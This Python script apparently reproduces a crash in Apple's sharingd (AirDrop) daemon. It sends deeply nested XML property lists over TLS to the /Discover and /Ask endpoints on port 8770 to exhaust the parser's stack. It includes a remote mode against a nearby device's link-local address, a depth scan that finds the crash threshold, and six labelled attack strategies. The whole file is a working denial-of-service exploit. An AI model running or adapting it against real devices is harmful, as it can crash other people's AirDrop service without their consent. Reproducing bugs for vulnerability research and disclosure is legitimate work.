#!/usr/bin/env python3
"""

Bug: XMLPlistScanner.scanDict() recurses for each nested <dict> element
with no depth limit. With ~500-2000 levels of nesting, the cooperative
thread stack (512KB) is exhausted, hitting the guard page → SIGBUS.

Signal:  SIGBUS (10) — EXC_BAD_ACCESS / KERN_PROTECTION_FAILURE
Affects: Foundation.framework (all Apple platforms)
Daemon:  /usr/libexec/sharingd (AirDrop)

Usage:
  # Local test (targets localhost sharingd):
  python3 reproduce_crash_002.py --local

  # Remote test (targets iPhone/Mac over AWDL):
  sudo python3 reproduce_crash_002.py --target fe80::1234:5678:abcd:ef01

  # Custom depth scan:
  python3 reproduce_crash_002.py --local --mode scan

  # Single depth test:
  python3 reproduce_crash_002.py --local --mode single --depth 2000
"""

import argparse
import ctypes
import ctypes.util
import glob
import os
import plistlib
import socket
import ssl
import subprocess
import sys
import time
from datetime import datetime



TARGET_PORT = 8770


def get_awdl_scope_id():
    try:
        libc = ctypes.CDLL(ctypes.util.find_library('c'))
        return libc.if_nametoindex(b'awdl0') or 19
    except Exception:
        return 19


def get_sharingd_pid():
    try:
        out = subprocess.check_output(["pgrep", "-x", "sharingd"], text=True).strip()
        return int(out.split("\n")[0]) if out else None
    except Exception:
        return None


def count_ips():
    return len(glob.glob(os.path.expanduser(
        "~/Library/Logs/DiagnosticReports/sharingd-*.ips"
    )))


def make_tls(target_ip, scope_id, timeout=10):
    raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
    raw.settimeout(timeout)
    raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)
    raw.connect((target_ip, TARGET_PORT, 0, scope_id))
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    tls = ctx.wrap_socket(raw, server_hostname="localhost")
    return tls, raw


def recv_response(tls, timeout=5.0):
    """Try to receive HTTP response."""
    tls.settimeout(timeout)
    try:
        data = b""
        while True:
            chunk = tls.recv(4096)
            if not chunk:
                break
            data += chunk
            if b"\r\n\r\n" in data:
                break
    except (socket.timeout, ssl.SSLError, OSError):
        pass
    return data




def build_nested_xml_plist(depth):
    """Build a deeply nested XML property list."""
    parts = [
        '<?xml version="1.0" encoding="UTF-8"?>',
        '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
        '"http://www.apple.com/DTDs/PropertyList-1.0.dtd">',
        '<plist version="1.0">',
    ]
    for i in range(depth):
        parts.append(f'<dict><key>k{i}</key>')
    parts.append('<string>trigger</string>')
    for i in range(depth):
        parts.append('</dict>')
    parts.append('</plist>')
    return '\n'.join(parts).encode('utf-8')


def build_discover_request(body, content_type="application/octet-stream"):
    """Build POST /Discover with given body."""
    header = (
        f"POST /Discover HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Content-Type: {content_type}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()
    return header + body


def build_ask_request(body, content_type="application/octet-stream"):
    """Build POST /Ask with given body."""
    header = (
        f"POST /Ask HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Content-Type: {content_type}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()
    return header + body


def build_nested_in_senderrecorddata(depth):
    """Nest XML plist inside SenderRecordData field of a binary plist."""
    inner_xml = build_nested_xml_plist(depth)
    body = plistlib.dumps({
        'SenderComputerName': 'Mac',
        'BundleID': 'com.apple.finder',
        'SenderRecordData': inner_xml,
    }, fmt=plistlib.FMT_BINARY)
    return body




def check_connectivity(target_ip, scope_id):
    """Verify target is reachable on port 8770 (TLS handshake is sufficient)."""
    try:
        tls, raw = make_tls(target_ip, scope_id)
        tls_version = tls.version()
        print(f"  Connectivity: OK (TLS {tls_version})")
        tls.close()
        raw.close()
        return True
    except Exception as e:
        print(f"  Connectivity: FAILED ({e})")
        return False



def send_and_check(target_ip, scope_id, request_bytes, label, is_local=False):
    """Send a request and check for crash."""
    pid_before = get_sharingd_pid() if is_local else None

    try:
        tls, raw = make_tls(target_ip, scope_id)
        print(f"    Sending {len(request_bytes)} bytes...")
        tls.sendall(request_bytes)

        resp = recv_response(tls, timeout=5)
        if resp:
            status = resp.split(b'\r\n')[0].decode('latin-1', errors='replace')
            print(f"    Response: {status} ({len(resp)} bytes)")
        else:
            print(f"    No response (server may be crashing)")

        try:
            tls.close()
        except Exception:
            pass
        try:
            raw.close()
        except Exception:
            pass

    except Exception as e:
        print(f"    Connection error: {e}")

    # Check for crash (local only)
    if is_local and pid_before:
        time.sleep(1.5)  # Give time for crash + respawn
        pid_after = get_sharingd_pid()
        if pid_after is None:
            print(f"    [!!!] sharingd is DOWN after {label}")
            time.sleep(3)
            pid_after = get_sharingd_pid()
            if pid_after and pid_after != pid_before:
                print(f"    [!!!] CRASH CONFIRMED: PID {pid_before} → {pid_after}")
                return "crash"
            elif not pid_after:
                print(f"    [!!!] sharingd NOT respawning")
                return "crash"
        elif pid_after != pid_before:
            print(f"    [!!!] CRASH CONFIRMED: PID {pid_before} → {pid_after}")
            return "crash"
        else:
            print(f"    [ ] No crash (PID still {pid_before})")
            return "ok"
    elif not is_local:
        # For remote targets, try reconnecting to check if target is still alive
        time.sleep(2)
        try:
            tls2, raw2 = make_tls(target_ip, scope_id)
            tls2.sendall(b"GET /Discover HTTP/1.1\r\nHost: localhost\r\n\r\n")
            r = recv_response(tls2, timeout=3)
            tls2.close()
            raw2.close()
            if r:
                print(f"    [ ] Target still alive")
                return "ok"
            else:
                print(f"    [?] Target may have crashed (no response on re-check)")
                return "maybe_crash"
        except Exception as e:
            print(f"    [!!!] Target unreachable after payload: {e}")
            return "crash"

    return "unknown"




def mode_single(target_ip, scope_id, depth, is_local):
    """Send a single deeply nested XML plist."""
    print(f"\n  [Single] Sending {depth}-level nested XML plist to /Discover")
    body = build_nested_xml_plist(depth)
    request = build_discover_request(body)
    result = send_and_check(target_ip, scope_id, request, f"depth={depth}", is_local)
    return result


def mode_scan(target_ip, scope_id, is_local):
    """Scan different nesting depths to find the crash threshold."""
    print(f"\n  [Depth Scan] Finding stack overflow threshold...")

    depths = [50, 100, 200, 300, 500, 750, 1000, 1500, 2000, 5000]
    crash_depth = None

    for depth in depths:
        print(f"\n  --- Depth {depth} ---")
        body = build_nested_xml_plist(depth)
        request = build_discover_request(body)
        result = send_and_check(target_ip, scope_id, request, f"depth={depth}", is_local)

        if result in ("crash", "maybe_crash"):
            crash_depth = depth
            print(f"\n  [!!!] Stack overflow at depth={depth}")
            break

        time.sleep(1)

    if crash_depth:
        print(f"\n  Stack overflow threshold: ~{crash_depth} nested dicts")
    else:
        print(f"\n  No crash detected up to depth {depths[-1]}")

    return crash_depth


def mode_all_strategies(target_ip, scope_id, is_local):
    """Run all strategies systematically."""
    print(f"\n  [All Strategies] Testing 6 attack vectors...")
    results = []

    strategies = [
        ("S1: XML /Discover depth=500", lambda: build_discover_request(
            build_nested_xml_plist(500), "application/x-apple-plist")),
        ("S2: XML /Discover octet-stream depth=500", lambda: build_discover_request(
            build_nested_xml_plist(500))),
        ("S3: XML /Discover depth=2000", lambda: build_discover_request(
            build_nested_xml_plist(2000))),
        ("S4: XML /Ask depth=1000", lambda: build_ask_request(
            build_nested_xml_plist(1000))),
        ("S5: XML in SenderRecordData depth=1000", lambda: build_discover_request(
            build_nested_in_senderrecorddata(1000))),
        ("S6: XML /Discover depth=5000", lambda: build_discover_request(
            build_nested_xml_plist(5000))),
    ]

    for name, build_fn in strategies:
        print(f"\n  === {name} ===")

        # Check if sharingd is alive before each attempt
        if is_local:
            pid = get_sharingd_pid()
            if not pid:
                print(f"    sharingd is down, waiting for respawn...")
                time.sleep(5)
                pid = get_sharingd_pid()
                if not pid:
                    print(f"    sharingd not respawning. Stopping.")
                    break

        request = build_fn()
        result = send_and_check(target_ip, scope_id, request, name, is_local)
        results.append((name, result))

        if result == "crash":
            print(f"\n  [!!!] CRASH triggered by: {name}")
            break

        time.sleep(1.5)

    return results


# ═══════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════

def main():
    parser = argparse.ArgumentParser(
        description="CRASH-002: SIGBUS Stack Overflow via XML Plist Recursion"
    )
    parser.add_argument("--target", help="Target IPv6 link-local address (remote)")
    parser.add_argument("--local", action="store_true", help="Test local sharingd (localhost)")
    parser.add_argument("--port", type=int, default=8770, help="Target port (default: 8770)")
    parser.add_argument("--mode", choices=["single", "scan", "all"],
                        default="all", help="Test mode (default: all)")
    parser.add_argument("--depth", type=int, default=2000,
                        help="Nesting depth for single mode (default: 2000)")
    parser.add_argument("--verbose", action="store_true", help="Verbose output")
    args = parser.parse_args()

    if not args.target and not args.local:
        parser.error("Specify --target <ipv6_addr> or --local")

    print("╔══════════════════════════════════════════════════════════════════╗")
    print(f"  Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("╚══════════════════════════════════════════════════════════════════╝")


    if args.local:
        # sharingd listens on awdl0, not loopback — use our own AWDL address
        try:
            out = subprocess.check_output(
                ["ifconfig", "awdl0"], text=True)
            for line in out.splitlines():
                if "inet6 fe80" in line:
                    target_ip = line.split()[1].split("%")[0]
                    break
            else:
                target_ip = "::1"
        except Exception:
            target_ip = "::1"
        scope_id = get_awdl_scope_id()
        is_local = True
        pid = get_sharingd_pid()
        if not pid:
            print("  [!] sharingd not running. Activate AirDrop first.")
            sys.exit(1)
        print(f"  sharingd PID: {pid}")
        ips_before = count_ips()
    else:
        target_ip = args.target
        scope_id = get_awdl_scope_id()
        is_local = False
        ips_before = 0

    # Connectivity check
    if not check_connectivity(target_ip, scope_id):
        print("  [!] Cannot reach target. Aborting.")
        sys.exit(1)

    print(f"\n{'='*70}")
    print(f"  CRASH-002 Reproducer")
    print(f"  Target: [{target_ip}]:{TARGET_PORT}" +
          (f" (scope {scope_id})" if scope_id else ""))
    print(f"  Mode:   {args.mode}")
    if args.mode == "single":
        print(f"  Depth:  {args.depth}")
    print(f"{'='*70}")

    start_time = time.time()

    if args.mode == "single":
        result = mode_single(target_ip, scope_id, args.depth, is_local)
    elif args.mode == "scan":
        result = mode_scan(target_ip, scope_id, is_local)
    elif args.mode == "all":
        result = mode_all_strategies(target_ip, scope_id, is_local)

    elapsed = time.time() - start_time

    # Final results
    print(f"\n{'='*70}")
    print(f"  RESULTS")
    print(f"{'='*70}")
    print(f"  Duration: {elapsed:.1f}s")

    if is_local:
        pid_after = get_sharingd_pid()
        ips_after = count_ips()
        new_ips = ips_after - ips_before
        print(f"  sharingd PID: {pid_after}")
        print(f"  New .ips reports: {new_ips}")
        if new_ips > 0:
            print(f"\n  [!!!] {new_ips} CRASH REPORT(S) GENERATED")
            print(f"  Check ~/Library/Logs/DiagnosticReports/sharingd-*.ips")

    if isinstance(result, list):
        # All strategies mode
        crashes = [r for r in result if r[1] in ("crash", "maybe_crash")]
        print(f"  Strategies tested: {len(result)}")
        print(f"  Crashes: {len(crashes)}")
        for name, status in result:
            marker = "[!!!]" if status == "crash" else "[?]" if status == "maybe_crash" else "[ ]"
            print(f"    {marker} {name}: {status}")
    elif isinstance(result, int):
        # Scan mode
        print(f"  Stack overflow threshold: ~{result} nested dicts")
    else:
        print(f"  Result: {result}")

    print(f"{'='*70}")


if __name__ == "__main__":
    main()
